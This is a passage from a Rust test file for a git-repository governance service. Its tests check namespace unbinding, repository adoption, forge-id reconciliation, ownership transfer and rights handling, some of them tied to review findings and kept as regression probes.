    .await);
    *f.bridge.race.lock().unwrap() = Some(f.vtc.state.git_ns.jobs_ks.clone());
    super::bridge::dispatch_due(&f.vtc.state).await.unwrap();
    let create = super::bridge::list_jobs(&f.vtc.state.git_ns.jobs_ks)
        .await
        .unwrap()
        .into_iter()
        .find(|j| j.kind == super::bridge::JobKind::CreateRepo)
        .unwrap();
    assert_eq!(create.state, super::bridge::JobState::Succeeded);
    assert!(create.result.is_some());
}

/// 9e — a repository an unbind left behind is shown to administrators only.
#[tokio::test]
async fn finding_9e_detached_repositories_of_an_unbound_namespace_are_hidden_from_members() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let ns = snap.repo_at(&res).unwrap().namespace_id.clone();
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/unbind",
        json!({ "namespace": ns }),
    )
    .await);
    let bob = ok(&send(&f.vtc.state, &f.bob, "view", json!({})).await);
    assert_eq!(bob["repos"], json!([]));
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let admin = super::view::build(&snap, super::view::Viewer::Administrator, None);
    assert_eq!(admin["repos"].as_array().unwrap().len(), 1);
}

/// 9g — under the default policy an external signer may give up their own
/// right (the policy admits resignation for anyone).
#[tokio::test]
async fn finding_9g_an_external_signer_resigns_under_the_default_policy() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    // An external signer's row, as a community with a permissive policy
    // would have granted it.
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let scope = Scope::Repo(snap.repo_at(&res).unwrap().id.clone());
    let mut set = store::get_rights(&f.vtc.state.git_ns, &scope)
        .await
        .unwrap();
    let mut row = set.rows[0].clone();
    row.subject = f.stranger.did.clone();
    row.right = super::model::Right::CommitSign;
    row.subject_was_member = false;
    set.rows.push(row);
    store::put_rights(&f.vtc.state.git_ns, &scope, &set)
        .await
        .unwrap();
    let body = ok(&send(
        &f.vtc.state,
        &f.stranger,
        "right/revoke",
        json!({ "subject": f.stranger.did, "right": "git.commit.sign", "resource": res }),
    )
    .await);
    assert_eq!(body["revoked"]["subject"], json!(f.stranger.did));
}

/// Closing the unbind gap: the role-derived grants a namespace's projection
/// published go back to the hook relay at unbind — queued for it at once,
/// and handed back (not withdrawn) by the projector — so a member keeps the
/// v0.1 right without waiting for their next membership event.
#[tokio::test]
async fn unbind_hands_role_derived_grants_back_to_the_hook_relay_at_once() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    map_members_to(&f, &res).await;
    let registry = MockRegistryClient::new();
    reconcile(&f, &registry).await;
    let carol = projection::tuple_key(&f.carol.did, "git.commit.sign", &res);
    let bob_own = projection::tuple_key(&f.bob.did, "git.repo.own", &res);
    assert!(registry.trust_records().await.contains_key(&carol));

    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let ns = snap.repo_at(&res).unwrap().namespace_id.clone();
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/unbind",
        json!({ "namespace": ns }),
    )
    .await);

    // Queued for the relay now, one grant per mapped member.
    let mut queued: Vec<(String, String)> = crate::hooks::list_jobs(&f.vtc.state.hooks_queue_ks)
        .await
        .unwrap()
        .into_iter()
        .filter(|j| j.op == crate::hooks::HookOp::Grant)
        .map(|j| (j.subject_did, j.resource))
        .collect();
    queued.sort();
    let mut expected = vec![
        (f.bob.did.clone(), res.clone()),
        (f.carol.did.clone(), res.clone()),
    ];
    expected.sort();
    assert_eq!(queued, expected);

    // The projector withdraws the namespace's own records, but hands the
    // role-derived ones back instead of deleting what the relay now owns.
    let report = reconcile(&f, &registry).await;
    assert_eq!(report.handed_back, 2, "bob's and carol's commit rights");
    let records = registry.trust_records().await;
    assert!(records.contains_key(&carol));
    assert!(!records.contains_key(&bob_own));
    assert!(
        !projection::published(&f.vtc.state)
            .await
            .unwrap()
            .contains_key(&carol),
        "no longer the projection's"
    );
    // A later pass leaves it alone.
    let again = reconcile(&f, &registry).await;
    assert_eq!((again.deleted, again.handed_back), (0, 0));
    assert!(registry.trust_records().await.contains_key(&carol));
}

// ── re-review R1: one row per name ──────────────────────────────────────────

fn rows_at(snap: &Snapshot, resource: &str) -> Vec<super::model::Repo> {
    snap.repos
        .iter()
        .filter(|r| r.resource == resource)
        .cloned()
        .collect()
}

/// R1 (a): deleted on the forge, then a new repository at the same name. The
/// old row must not linger for `repo_at` to pick at random — the reviewer saw
/// adoption resurrect it in 4 of 12 runs, so this runs repeatedly.
#[tokio::test]
async fn r1_a_name_reused_after_a_delete_is_recorded_once_and_adopted_as_the_new_repository() {
    for run in 0..8 {
        let f = fixture().await;
        let ns = bind_bridge(&f).await;
        adopt_with_forge_id(&f, "github.com/acme/widgets", "100").await;
        ok(&event(
            &f,
            &ns,
            json!({ "type": "repoDeleted", "forgeId": "100", "resource": "github.com/acme/widgets" }),
        )
        .await);
        ok(&event(
            &f,
            &ns,
            json!({ "type": "repoCreatedUnmanaged", "forgeId": "200", "resource": "github.com/acme/widgets" }),
        )
        .await);
        let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
        let at = rows_at(&snap, "github.com/acme/widgets");
        assert_eq!(at.len(), 1, "run {run}: {at:?}");
        assert_eq!(at[0].forge_id.as_deref(), Some("200"), "run {run}");

        ok(&send(
            &f.vtc.state,
            &f.admin,
            "repo/adopt",
            json!({ "resource": "github.com/acme/widgets", "owners": [f.carol.did] }),
        )
        .await);
        let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
        let repo = snap.repo_at("github.com/acme/widgets").unwrap().clone();
        assert_eq!(repo.state, RepoState::Active, "run {run}");
        assert_eq!(repo.forge_id.as_deref(), Some("200"), "run {run}");

        // The deleted repository's id, renamed: nothing of the new one moves.
        ok(&event(
            &f,
            &ns,
            json!({ "type": "repoRenamed", "forgeId": "100", "from": "github.com/acme/widgets", "to": "github.com/acme/widgets-old" }),
        )
        .await);
        let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
        assert!(
            snap.repo_at("github.com/acme/widgets-old").is_none(),
            "run {run}"
        );
        assert!(
            snap.rows(&Scope::Repo(repo.id.clone()))
                .iter()
                .any(|r| r.subject == f.carol.did),
            "run {run}"
        );
    }
}

/// R1 (b): unbound and bound again, then the bridge reports what is on the
/// forge. The row the unbind detached is taken up again when it is the same
/// repository, and folded away when it is not — never left beside a new one.
#[tokio::test]
async fn r1_b_after_unbind_and_rebind_a_name_is_recorded_once() {
    for (run, fid) in ["100", "200", "100", "200", "100", "200"]
        .into_iter()
        .enumerate()
    {
        let f = fixture().await;
        let ns = bind_bridge(&f).await;
        adopt_with_forge_id(&f, "github.com/acme/widgets", "100").await;
        ok(&send(
            &f.vtc.state,
            &f.admin,
            "namespace/unbind",
            json!({ "namespace": ns }),
        )
        .await);
        let ns = bind_bridge(&f).await;
        ok(&event(
            &f,
            &ns,
            json!({ "type": "repoCreatedUnmanaged", "forgeId": fid, "resource": "github.com/acme/widgets" }),
        )
        .await);
        let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
        let at = rows_at(&snap, "github.com/acme/widgets");
        assert_eq!(at.len(), 1, "run {run}: {at:?}");
        assert_eq!(at[0].forge_id.as_deref(), Some(fid), "run {run}");
        assert_eq!(at[0].state, RepoState::Unmanaged, "run {run}");
        assert_eq!(at[0].namespace_id, ns, "run {run}");
        assert!(
            snap.rows(&Scope::Repo(at[0].id.clone())).is_empty(),
            "run {run}"
        );
    }
}

/// R1: adopting a detached row with no event in between forgets its forge id,
/// so the inspection names whatever is at the name now.
#[tokio::test]
async fn r1_adopting_a_detached_repository_forgets_its_old_forge_id() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    adopt_with_forge_id(&f, "github.com/acme/widgets", "100").await;
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/unbind",
        json!({ "namespace": ns }),
    )
    .await);
    bind_bridge(&f).await;
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/adopt",
        json!({ "resource": "github.com/acme/widgets", "owners": [f.carol.did] }),
    )
    .await);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let at = rows_at(&snap, "github.com/acme/widgets");
    assert_eq!(at.len(), 1);
    assert_eq!(at[0].state, RepoState::Active);
    assert_eq!(at[0].forge_id, None);
}

// ── re-review R3: every member-row writer takes the edit lock ───────────────

/// The removal ceremony writes the member row under the members edit lock,
/// so it cannot interleave with an `accountLinked` (which reads and writes
/// the row under it): a link that lands after the removal finds the member
/// gone and records nothing, and never writes back a pre-removal copy.
#[tokio::test]
async fn r3_a_removal_and_an_account_link_are_serialised_on_the_member_row() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    let _ = link(&f, &f.bob).await;
    let job = f.bridge.jobs.lock().unwrap().last().unwrap().1["jobId"].clone();

    let held = crate::members::storage::edit_lock().await;
    let state = f.vtc.state.clone();
    let bob = f.bob.did.clone();
    let removal = tokio::spawn(async move {
        crate::ceremony::apply(
            &state,
            crate::ceremony::EffectPlan::Depart {
                subject: bob,
                disposition: Some("tombstone".into()),
            },
            TEST_VTC_DID,
        )
        .await
        .map(|_| ())
    });
    tokio::time::sleep(Duration::from_millis(200)).await;
    let m = crate::members::get_member(&f.vtc.state.members_ks, &f.bob.did)
        .await
        .unwrap()
        .unwrap();
    assert!(
        m.removed_at.is_none(),
        "the removal waits for the edit lock rather than writing past it"
    );
    drop(held);
    removal.await.unwrap().unwrap();

    let _ = event(
        &f,
        &ns,
        json!({ "type": "accountLinked", "jobId": job, "account": { "forge": "github.com", "id": "9", "login": "bob" } }),
    )
    .await;
    let m = crate::members::get_member(&f.vtc.state.members_ks, &f.bob.did)
        .await
        .unwrap()
        .unwrap();
    assert!(
        m.removed_at.is_some(),
        "the link did not resurrect the member"
    );
    assert!(m.extensions.get("forges").is_none());
}

// ── re-review R4: a transfer hands over ownership as durable as the caller's ─

async fn own_rows(f: &Fixture, res: &str) -> Vec<super::model::RightRow> {
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    snap.rows(&Scope::Repo(snap.repo_at(res).unwrap().id.clone()))
        .iter()
        .filter(|r| r.right == super::model::Right::RepoOwn)
        .cloned()
        .collect()
}

#[tokio::test]
async fn r4_a_transfer_leaves_the_recipient_as_permanent_an_owner_as_the_caller_was() {
    let f = fixture_with(GitNsConfig {
        elevated_requires_admin: false,
        ..GitNsConfig::default()
    })
    .await;
    let res = active_repo(&f).await;
    let later = "2099-01-01T00:00:00Z";
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "right/grant",
        json!({ "subject": f.carol.did, "right": "git.repo.own", "resource": res, "expiresAt": later }),
    )
    .await);

    // Bob, a permanent owner, hands over to Carol, who holds an expiring one:
    // she must end with a permanent record, or the repository is ownerless
    // when hers lapses.
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "repo/transfer",
        json!({ "resource": res, "to": f.carol.did }),
    )
    .await);
    let rows = own_rows(&f, &res).await;
    assert!(rows.iter().all(|r| r.subject != f.bob.did));
    let carol: Vec<_> = rows.iter().filter(|r| r.subject == f.carol.did).collect();
    assert_eq!(carol.len(), 1);
    assert_eq!(carol[0].expires_at, None);

    // An owner whose record expires hands over no more than that.
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "right/grant",
        json!({ "subject": f.bob.did, "right": "git.repo.own", "resource": res, "expiresAt": later }),
    )
    .await);
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "repo/transfer",
        json!({ "resource": res, "to": f.admin.did }),
    )
    .await);
    let rows = own_rows(&f, &res).await;
    let admin: Vec<_> = rows.iter().filter(|r| r.subject == f.admin.did).collect();
    assert_eq!(admin.len(), 1);
    assert_eq!(
        admin[0].expires_at,
        Some(vti_rooms::clock::parse_rfc3339(later).unwrap()),
        "the recipient inherits the caller's expiry"
    );
}

/// Re-review of b0e67823: the verifier's probes for R1, kept as regression
/// tests (the looping sequences cut to 20 runs each).
mod r1_probes {
    use super::super::model::{Repo, Right};
    use super::*;

    const X: &str = "github.com/acme/widgets";
    const Z: &str = "github.com/acme/widgets-old";

    fn live_at(snap: &Snapshot, res: &str) -> Vec<Repo> {
        snap.repos
            .iter()
            .filter(|r| r.resource == res && r.state != RepoState::Detached)
            .cloned()
            .collect()
    }
    fn all_at(snap: &Snapshot, res: &str) -> Vec<Repo> {
        snap.repos
            .iter()
            .filter(|r| r.resource == res)
            .cloned()
            .collect()
    }
    fn rng(seed: &mut u64) -> u64 {
        *seed = seed
            .wrapping_mul(6364136223846793005)
            .wrapping_add(1442695040888963407);
        *seed >> 33
    }
    async fn snap(f: &Fixture) -> Snapshot {
        Snapshot::load(&f.vtc.state.git_ns).await.unwrap()
    }

    async fn answer_latest_inspect(f: &Fixture, res: &str, fid: &str) {
        let mut jobs: Vec<_> = super::super::bridge::list_jobs(&f.vtc.state.git_ns.jobs_ks)
            .await
            .unwrap()
            .into_iter()
            .filter(|j| {
                j.kind == super::super::bridge::JobKind::Inspect
                    && j.payload["repo"] == res
                    && j.result.is_none()
            })
            .collect();
        jobs.sort_by_key(|j| j.created_at);
        let j = jobs.last().expect("an inspect job");
        ok(&send(
            &f.vtc.state,
            &f.bridge_party,
            "bridge/result",
            json!({
                "jobId": j.job_id, "outcome": "succeeded",
                "repo": { "resource": res, "forgeId": fid },
                "steps": [{ "step": "requiredCheck", "outcome": "unchanged" }],
            }),
        )
        .await);
    }

    async fn adopt(f: &Fixture, res: &str, owner: &Party) -> TrustTaskOutcome {
        send(
            &f.vtc.state,
            &f.admin,
            "repo/adopt",
            json!({ "resource": res, "owners": [owner.did] }),
        )
        .await
    }

    fn carol_holds(s: &Snapshot, id: &str, carol: &str) -> bool {
        s.rows(&Scope::Repo(id.to_string()))
            .iter()
            .any(|r| r.subject == carol && r.right == Right::RepoOwn)
    }

    /// Sequence A: delete(100) + createdUnmanaged(200), orders and field shapes varied.
    #[tokio::test]
    async fn p_r1_seq_a_loop() {
        for run in 0..20u64 {
            let mut seed = run * 7919 + 13;
            let f = fixture().await;
            let ns = bind_bridge(&f).await;
            ok(&adopt(&f, X, &f.bob).await);
            answer_latest_inspect(&f, X, "100").await;
            let del = match rng(&mut seed) % 3 {
                0 => json!({ "type": "repoDeleted", "forgeId": "100", "resource": X }),
                1 => json!({ "type": "repoDeleted", "resource": X, "forgeId": "100" }),
                _ => json!({ "resource": X, "forgeId": "100", "type": "repoDeleted" }),
            };
            let create = json!({ "type": "repoCreatedUnmanaged", "forgeId": "200", "resource": X });
            let order = rng(&mut seed) % 2;
            if order == 0 {
                ok(&event(&f, &ns, del.clone()).await);
                ok(&event(&f, &ns, create.clone()).await);
            } else {
                ok(&event(&f, &ns, create.clone()).await);
                ok(&event(&f, &ns, del.clone()).await);
            }
            // occasionally a duplicate create
            if rng(&mut seed).is_multiple_of(2) {
                ok(&event(&f, &ns, create.clone()).await);
            }
            let s = snap(&f).await;
            let live = live_at(&s, X);
            assert_eq!(
                live.len(),
                1,
                "run {run} order {order} del {del}: {:?}",
                all_at(&s, X)
            );
            assert_eq!(live[0].forge_id.as_deref(), Some("200"), "run {run}");
            assert!(s.repos.iter().all(|r| r.forge_id.as_deref() != Some("100") || r.state == RepoState::Detached), "run {run}");
            ok(&adopt(&f, X, &f.carol).await);
            let s = snap(&f).await;
            let repo = s.repo_at(X).unwrap().clone();
            assert_eq!(
                repo.forge_id.as_deref(),
                Some("200"),
                "run {run}: adopt bound stale {:?}",
                all_at(&s, X)
            );
            assert_eq!(live_at(&s, X).len(), 1, "run {run}");
            let _ = event(
                &f,
                &ns,
                json!({ "type": "repoRenamed", "forgeId": "100", "from": X, "to": Z }),
            )
            .await;
            let s = snap(&f).await;
            assert!(
                s.repo_at(Z).is_none(),
                "run {run}: moved {:?}",
                s.repo_at(Z)
            );
            let now = s.repo_at(X).unwrap();
            assert_eq!(now.id, repo.id, "run {run}");
            assert!(carol_holds(&s, &repo.id, &f.carol.did), "run {run}");
        }
    }

    /// Sequence B: unbind + rebind + createdUnmanaged, with repeat cycles.
    #[tokio::test]
    async fn p_r1_seq_b_loop() {
        for run in 0..20u64 {
            let mut seed = run * 104729 + 7;
            let f = fixture().await;
            let mut ns = bind_bridge(&f).await;
            ok(&adopt(&f, X, &f.bob).await);
            answer_latest_inspect(&f, X, "100").await;
            let cycles = 1 + rng(&mut seed) % 3;
            let mut cur = "100".to_string();
            for c in 0..cycles {
                ok(&send(
                    &f.vtc.state,
                    &f.admin,
                    "namespace/unbind",
                    json!({ "namespace": ns }),
                )
                .await);
                ns = bind_bridge(&f).await;
                let fid = if rng(&mut seed).is_multiple_of(2) {
                    "100".to_string()
                } else {
                    format!("{}", 200 + run * 10 + c)
                };
                ok(&event(
                    &f,
                    &ns,
                    json!({ "type": "repoCreatedUnmanaged", "forgeId": fid, "resource": X }),
                )
                .await);
                let s = snap(&f).await;
                assert_eq!(
                    all_at(&s, X).len(),
                    1,
                    "run {run} c {c}: {:?}",
                    all_at(&s, X)
                );
                assert_eq!(live_at(&s, X)[0].forge_id.as_deref(), Some(fid.as_str()));
                // adopt, and inspection confirms the fid
                ok(&adopt(&f, X, &f.carol).await);
                let s = snap(&f).await;
                let r = s.repo_at(X).unwrap().clone();
                assert_eq!(r.forge_id.as_deref(), Some(fid.as_str()), "run {run} c {c}");
                assert_eq!(live_at(&s, X).len(), 1);
                cur = fid;
            }
            let s = snap(&f).await;
            let repo = s.repo_at(X).unwrap().clone();
            if cur != "100" {
                let _ = event(
                    &f,
                    &ns,
                    json!({ "type": "repoRenamed", "forgeId": "100", "from": X, "to": Z }),
                )
                .await;
                let s = snap(&f).await;
                assert!(
                    s.repo_at(Z).is_none(),
                    "run {run}: rename of 100 moved {:?}",
                    s.repo_at(Z)
                );
                assert!(carol_holds(&s, &repo.id, &f.carol.did), "run {run}");
            }
        }
    }

    /// Unbind+rebind, adopt directly (no event), then a rename of the old id before inspection.
    #[tokio::test]
    async fn p_r1_adopt_detached_then_rename_old_id_before_inspection() {
        let f = fixture().await;
        let ns = bind_bridge(&f).await;
        ok(&adopt(&f, X, &f.bob).await);
        answer_latest_inspect(&f, X, "100").await;
        ok(&send(
            &f.vtc.state,
            &f.admin,
            "namespace/unbind",
            json!({ "namespace": ns }),
        )
        .await);
        let ns = bind_bridge(&f).await;
        ok(&adopt(&f, X, &f.carol).await);
        let s = snap(&f).await;
        let id = s.repo_at(X).unwrap().id.clone();
        assert_eq!(s.repo_at(X).unwrap().forge_id, None);
        let _ = event(
            &f,
            &ns,
            json!({ "type": "repoRenamed", "forgeId": "100", "from": X, "to": Z }),
        )
        .await;
        let s = snap(&f).await;
        assert!(
            s.repo_at(Z).is_none(),
            "a row with no forge id is never moved by a rename"
        );
        let at = s.repo_at(X).unwrap();
        assert_eq!(at.id, id);
        assert_eq!(at.forge_id, None);
        assert!(carol_holds(&s, &id, &f.carol.did));
    }

    /// createdUnmanaged over a pendingCreate reservation.
    #[tokio::test]
    async fn p_r1_created_over_pending_create() {
        let f = fixture().await;
        let ns = bind_bridge(&f).await;
        ok(&send(
            &f.vtc.state,
            &f.admin,
            "repo/create",
            json!({ "namespace": ns, "name": "widgets", "visibility": "public", "owners": [f.bob.did] }),
        )
        .await);
        let s = snap(&f).await;
        assert_eq!(s.repo_at(X).unwrap().state, RepoState::PendingCreate);
        ok(&event(
            &f,
            &ns,
            json!({ "type": "repoCreatedUnmanaged", "forgeId": "300", "resource": X }),
        )
        .await);
        let s = snap(&f).await;
        let at = all_at(&s, X);
        assert_eq!(at.len(), 1, "{at:?}");
        assert_eq!(at[0].state, RepoState::PendingCreate);
        assert_eq!(at[0].forge_id, None);
    }

    /// Suspected gap: a reservation at X, and forge id 200 known at Y — created(200, X).
    #[tokio::test]
    async fn p_r1_created_by_id_over_pending_create() {
        let f = fixture().await;
        let ns = bind_bridge(&f).await;
        let y = "github.com/acme/other";
        ok(&event(
            &f,
            &ns,
            json!({ "type": "repoCreatedUnmanaged", "forgeId": "200", "resource": y }),
        )
        .await);
        ok(&send(
            &f.vtc.state,
            &f.admin,
            "repo/create",
            json!({ "namespace": ns, "name": "widgets", "visibility": "public", "owners": [f.bob.did] }),
        )
        .await);
        ok(&event(
            &f,
            &ns,
            json!({ "type": "repoCreatedUnmanaged", "forgeId": "200", "resource": X }),
        )
        .await);
        let s = snap(&f).await;
        let at = live_at(&s, X);
        assert_eq!(at.len(), 1, "two live rows at X: {at:?}");
    }

    /// Suspected gap: an adopted row at X with forge id None (pre-inspection), forge id 200 known at Y.
    #[tokio::test]
    async fn p_r1_created_by_id_over_forge_less_adopted_row() {
        let f = fixture().await;
        let ns = bind_bridge(&f).await;
        let y = "github.com/acme/other";
        ok(&event(
            &f,
            &ns,
            json!({ "type": "repoCreatedUnmanaged", "forgeId": "200", "resource": y }),
        )
        .await);
        ok(&adopt(&f, X, &f.carol).await); // forge id None until inspection
        ok(&event(
            &f,
            &ns,
            json!({ "type": "repoCreatedUnmanaged", "forgeId": "200", "resource": X }),
        )
        .await);
        let s = snap(&f).await;
        let at = live_at(&s, X);
        assert_eq!(at.len(), 1, "two live rows at X: {at:?}");
    }

    /// A row found by forge id at a different name gets moved; a governed row at X under another id is folded.
    #[tokio::test]
    async fn p_r1_row_by_forge_id_is_moved() {
        let f = fixture().await;
        let ns = bind_bridge(&f).await;
        let y = "github.com/acme/other";
        ok(&adopt(&f, y, &f.carol).await);
        answer_latest_inspect(&f, y, "200").await;
        ok(&adopt(&f, X, &f.bob).await);
        answer_latest_inspect(&f, X, "300").await;
        let s = snap(&f).await;
        let yid = s.repo_at(y).unwrap().id.clone();
        let xid = s.repo_at(X).unwrap().id.clone();
        ok(&event(
            &f,
            &ns,
            json!({ "type": "repoCreatedUnmanaged", "forgeId": "200", "resource": X }),
        )
        .await);
        let s = snap(&f).await;
        assert!(s.repo_at(y).is_none(), "{:?}", s.repo_at(y));
        let at = all_at(&s, X);
        assert_eq!(at.len(), 1, "{at:?}");
        assert_eq!(at[0].id, yid);
        assert_eq!(at[0].forge_id.as_deref(), Some("200"));
        assert!(carol_holds(&s, &yid, &f.carol.did));
        assert!(s.repos.iter().all(|r| r.id != xid), "300 folded");
        assert!(s.rows(&Scope::Repo(xid)).is_empty());
    }

    /// An inspection never records a forge id another live repository holds.
    #[tokio::test]
    async fn an_inspection_does_not_give_a_second_row_a_forge_id_already_held() {
        let f = fixture().await;
        let _ns = bind_bridge(&f).await;
        let y = "github.com/acme/other";
        ok(&adopt(&f, y, &f.carol).await);
        answer_latest_inspect(&f, y, "200").await;
        ok(&adopt(&f, X, &f.bob).await);
        answer_latest_inspect(&f, X, "200").await;
        let s = snap(&f).await;
        assert_eq!(s.repo_at(X).unwrap().forge_id, None);
        assert!(
            s.repo_at(X)
                .unwrap()
                .last_error
                .as_deref()
                .unwrap()
                .contains("200")
        );
        assert_eq!(
            s.repos
                .iter()
                .filter(|r| r.forge_id.as_deref() == Some("200"))
                .count(),
            1
        );
    }

    /// Two live rows at one name are an error to act on, never a guess.
    #[tokio::test]
    async fn two_governed_rows_at_one_name_are_refused_not_guessed() {
        let f = fixture().await;
        let _ns = bind_bridge(&f).await;
        ok(&adopt(&f, X, &f.bob).await);
        let s = snap(&f).await;
        let mut twin = s.repo_at(X).unwrap().clone();
        twin.id = "repo_twin".into();
        store::put_repo(&f.vtc.state.git_ns.ks, &twin)
            .await
            .unwrap();
        let s = snap(&f).await;
        assert!(s.lookup_repo(X).is_err());
        assert!(s.repo_at(X).is_none());
        let out = grant(&f, &f.admin, &f.carol.did, "git.commit.sign", X).await;
        assert_eq!(code(&out), "unavailable");
        let out = adopt(&f, X, &f.carol).await;
        assert_eq!(code(&out), "unavailable");
    }

    // ── the verifier's recheck of c6df22af ──
    const Y: &str = "github.com/acme/other";
    fn live_with_fid(s: &Snapshot, fid: &str) -> Vec<Repo> {
        s.repos
            .iter()
            .filter(|r| r.state != RepoState::Detached && r.forge_id.as_deref() == Some(fid))
            .cloned()
            .collect()
    }
    fn assert_invariants(s: &Snapshot, ctx: &str) {
        let mut names = std::collections::BTreeMap::<String, usize>::new();
        let mut fids = std::collections::BTreeMap::<String, usize>::new();
        for r in s.repos.iter().filter(|r| r.state != RepoState::Detached) {
            *names.entry(r.resource.clone()).or_default() += 1;
            if let Some(f) = &r.forge_id {
                *fids.entry(f.clone()).or_default() += 1;
            }
        }
        assert!(
            names.values().all(|n| *n <= 1),
            "{ctx}: two live rows at a name {:?}",
            s.repos
        );
        assert!(
            fids.values().all(|n| *n <= 1),
            "{ctx}: two live rows with a forge id {:?}",
            s.repos
        );
    }
    async fn ev(f: &Fixture, ns: &str, v: Value) {
        ok(&event(f, ns, v).await);
    }

    /// (a) created(200, X) with 200 known at Y (unmanaged or adopted) and a reservation at X.
    #[tokio::test]
    async fn rc_a_over_reservation_loop() {
        for run in 0..20u64 {
            let mut seed = run * 31 + 5;
            let f = fixture().await;
            let ns = bind_bridge(&f).await;
            let adopted_y = rng(&mut seed).is_multiple_of(2);
            if adopted_y {
                ok(&adopt(&f, Y, &f.carol).await);
                answer_latest_inspect(&f, Y, "200").await;
            } else {
                ev(
                    &f,
                    &ns,
                    json!({ "type": "repoCreatedUnmanaged", "forgeId": "200", "resource": Y }),
                )
                .await;
            }
            let before_y = snap(&f).await.repo_at(Y).unwrap().clone();
            ok(&send(
                &f.vtc.state,
                &f.admin,
                "repo/create",
                json!({ "namespace": ns, "name": "widgets", "visibility": "public", "owners": [f.bob.did] }),
            )
            .await);
            let reps = 1 + rng(&mut seed) % 2;
            for _ in 0..reps {
                ev(
                    &f,
                    &ns,
                    json!({ "type": "repoCreatedUnmanaged", "forgeId": "200", "resource": X }),
                )
                .await;
            }
            let s = snap(&f).await;
            let at = all_at(&s, X);
            assert_eq!(at.len(), 1, "run {run} adopted_y {adopted_y}: {at:?}");
            assert_eq!(at[0].state, RepoState::PendingCreate, "run {run}");
            assert_eq!(at[0].forge_id, None, "run {run}");
            let y = s.repo_at(Y).unwrap();
            assert_eq!(
                (y.id.clone(), y.state, y.forge_id.clone()),
                (
                    before_y.id.clone(),
                    before_y.state,
                    before_y.forge_id.clone()
                ),
                "run {run}"
            );
            assert_invariants(&s, &format!("run {run}"));
        }
    }

    /// (b) created(200, X) over an adopted row at X with no forge id yet, 200 known at Y; then X's inspection says 200.
    #[tokio::test]
    async fn rc_b_over_fresh_adoption_loop() {
        for run in 0..20u64 {
            let mut seed = run * 97 + 3;
            let f = fixture().await;
            let ns = bind_bridge(&f).await;
            let adopted_y = rng(&mut seed).is_multiple_of(2);
            let y_first = rng(&mut seed).is_multiple_of(2);
            if !y_first {
                ok(&adopt(&f, X, &f.carol).await);
            }
            if adopted_y {
                ok(&adopt(&f, Y, &f.bob).await);
                answer_latest_inspect(&f, Y, "200").await;
            } else {
                ev(
                    &f,
                    &ns,
                    json!({ "type": "repoCreatedUnmanaged", "forgeId": "200", "resource": Y }),
                )
                .await;
            }
            if y_first {
                ok(&adopt(&f, X, &f.carol).await);
            }
            let xid = snap(&f).await.repo_at(X).unwrap().id.clone();
            ev(
                &f,
                &ns,
                json!({ "type": "repoCreatedUnmanaged", "forgeId": "200", "resource": X }),
            )
            .await;
            let s = snap(&f).await;
            let at = all_at(&s, X);
            assert_eq!(at.len(), 1, "run {run}: {at:?}");
            assert_eq!(at[0].id, xid);
            assert_eq!(at[0].forge_id, None, "run {run}");
            assert!(carol_holds(&s, &xid, &f.carol.did));
            assert_eq!(s.repo_at(Y).unwrap().forge_id.as_deref(), Some("200"));
            assert_invariants(&s, &format!("run {run} pre-inspect"));
            answer_latest_inspect(&f, X, "200").await;
            let s = snap(&f).await;
            assert_eq!(s.repo_at(X).unwrap().forge_id, None, "run {run}");
            assert!(
                s.repo_at(X)
                    .unwrap()
                    .last_error
                    .as_deref()
                    .unwrap_or("")
                    .contains("200")
            );
            assert_eq!(live_with_fid(&s, "200").len(), 1);
            assert_invariants(&s, &format!("run {run} post-inspect"));
        }
    }

    /// Rename window: a row with no forge id (fresh adopt, or re-adopt after unbind) is never moved by a rename.
    #[tokio::test]
    async fn rc_rename_window_loop() {
        for run in 0..20u64 {
            let mut seed = run * 13 + 1;
            let f = fixture().await;
            let mut ns = bind_bridge(&f).await;
            let variant = rng(&mut seed) % 3;
            if variant == 0 {
                ok(&adopt(&f, X, &f.bob).await);
                answer_latest_inspect(&f, X, "100").await;
                ok(&send(
                    &f.vtc.state,
                    &f.admin,
                    "namespace/unbind",
                    json!({ "namespace": ns }),
                )
                .await);
                ns = bind_bridge(&f).await;
            }
            ok(&adopt(&f, X, &f.carol).await);
            let s = snap(&f).await;
            let id = s.repo_at(X).unwrap().id.clone();
            assert_eq!(s.repo_at(X).unwrap().forge_id, None);
            let ev_json = if variant == 2 {
                json!({ "type": "repoRenamed", "from": X, "to": Z })
            } else {
                json!({ "type": "repoRenamed", "forgeId": "100", "from": X, "to": Z })
            };
            let kind = if rng(&mut seed).is_multiple_of(2) {
                "repoRenamed"
            } else {
                "repoTransferred"
            };
            let mut e = ev_json.clone();
            e["type"] = json!(kind);
            let _ = event(&f, &ns, e).await;
            let s = snap(&f).await;
            assert!(s.repo_at(Z).is_none(), "run {run} v{variant} {kind}: moved");
            let at = s.repo_at(X).unwrap();
            assert_eq!(at.id, id);
            assert_eq!(at.state, RepoState::Active, "run {run}: {:?}", at.state);
            assert!(carol_holds(&s, &id, &f.carol.did));
            // Its inspection then reconciles it.
            answer_latest_inspect(&f, X, "300").await;
            assert_eq!(
                snap(&f).await.repo_at(X).unwrap().forge_id.as_deref(),
                Some("300")
            );
            assert_invariants(&snap(&f).await, &format!("run {run}"));
        }
    }

    /// A detached row keeping forge id 200 and a live row holding 200: created(200, X) / rename(200) must act on the live one.
